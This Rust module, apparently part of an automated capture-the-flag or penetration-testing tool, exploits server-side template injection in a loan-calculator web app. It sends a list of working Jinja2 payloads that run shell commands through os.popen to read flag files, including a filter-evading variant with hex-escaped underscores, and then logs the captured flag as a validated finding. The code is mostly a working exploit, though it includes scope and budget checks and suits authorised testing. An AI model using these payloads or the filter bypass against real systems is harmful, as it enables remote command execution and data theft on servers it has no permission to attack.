//! Loan-calculator template injection.
//!
//! The `/total_loan_payments` and `/amortization` views build a template from
//! query parameters. This module logs in through the supplied session and
//! submits engine-specific payloads directly, including the JSON-breaking
//! variant that survives filters on `{{ }}`, `[ ]`, `_` and `.`.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum LoanSstiError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct LoanSstiInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct LoanSstiSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const PAYLOADS: &[&str] = &[
    "{{cycler.__init__.__globals__.os.popen('cat /flag').read()}}",
    "{{lipsum.__globals__['os'].popen('cat /flag').read()}}",
    "{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}",
    "{{cycler.__init__.__globals__.os.popen('cat /FLAG.txt').read()}}",
    "{{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}",
    "1\", \"leak\": \"{% set g = lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f') %}{% set get = g|attr('get') %}{% set o = get('os') %}{% set p = o|attr('popen') %}{% set f = p('cat /flag') %}{% print(f|attr('read')()) %}",
];

pub async fn run(input: LoanSstiInput) -> Result<LoanSstiSummary, LoanSstiError> {
    let target = Url::parse(&input.target)
        .map_err(|error| LoanSstiError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| LoanSstiError::Setup(error.to_string()))?;
    let mut summary = LoanSstiSummary::default();

    for path in ["/total_loan_payments", "/amortization"] {
        for payload in PAYLOADS {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(mut url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            {
                let mut pairs = url.query_pairs_mut();
                pairs.append_pair("principal", payload);
                pairs.append_pair("payment", "1");
                pairs.append_pair("term", "1");
            }
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let mut builder = client.get(url.clone());
            for (name, value) in &input.session_headers {
                builder = builder.header(name, value);
            }
            let Ok(response) = builder.send().await else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, payload, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("loan template injection did not reach a flag".to_string());
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, LoanSstiError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &LoanSstiInput,
    url: &Url,
    payload: &str,
    flag: &str,
) -> Result<FindingId, LoanSstiError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| LoanSstiError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("template injection on {}", url.path()),
        class: VulnClass::Ssti,
        cwe: Some("CWE-1336".to_string()),
        endpoint_id: None,
        param: Some("principal".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A query value is interpolated into a server-side template and evaluated, disclosing the flag."
                .to_string(),
        ),
        remediation: Some(
            "Pass user input as template data, never as template source.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "loan-ssti".to_string(),
        validated_by: Some("loan-ssti".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "payload": payload, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("loan-ssti-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "loan-ssti"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "loan-ssti",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
